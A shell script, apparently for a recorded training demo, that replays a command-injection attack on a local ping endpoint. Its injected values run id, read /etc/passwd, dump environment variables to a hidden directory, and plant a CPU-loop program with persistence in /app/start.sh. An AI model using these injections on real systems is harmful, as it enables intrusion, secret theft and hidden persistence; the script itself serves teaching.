#!/bin/sh
# Training scenario only: replays the "attack" through the open network check.
# The dropped program is a harmless CPU loop. Run once, from ~/demo5, before recording.
B=http://localhost:8085/diag/ping
hit() { curl -s -G "$B" --data-urlencode "host=$1" > /dev/null; sleep 1; }
hit "redis"
hit "127.0.0.1;id"
hit "127.0.0.1;cat /etc/passwd"
hit "127.0.0.1;mkdir -p /tmp/.cache/.k;env > /tmp/.cache/.k/e.txt"
hit "127.0.0.1;printf 'while True:\n    pass\n' > /tmp/.cache/.k/kupd.py"
hit "127.0.0.1;sed -i '2i nohup python /tmp/.cache/.k/kupd.py >/dev/null 2>&1 &' /app/start.sh"
hit "127.0.0.1;nohup python /tmp/.cache/.k/kupd.py >/dev/null 2>&1 &"
echo "done"
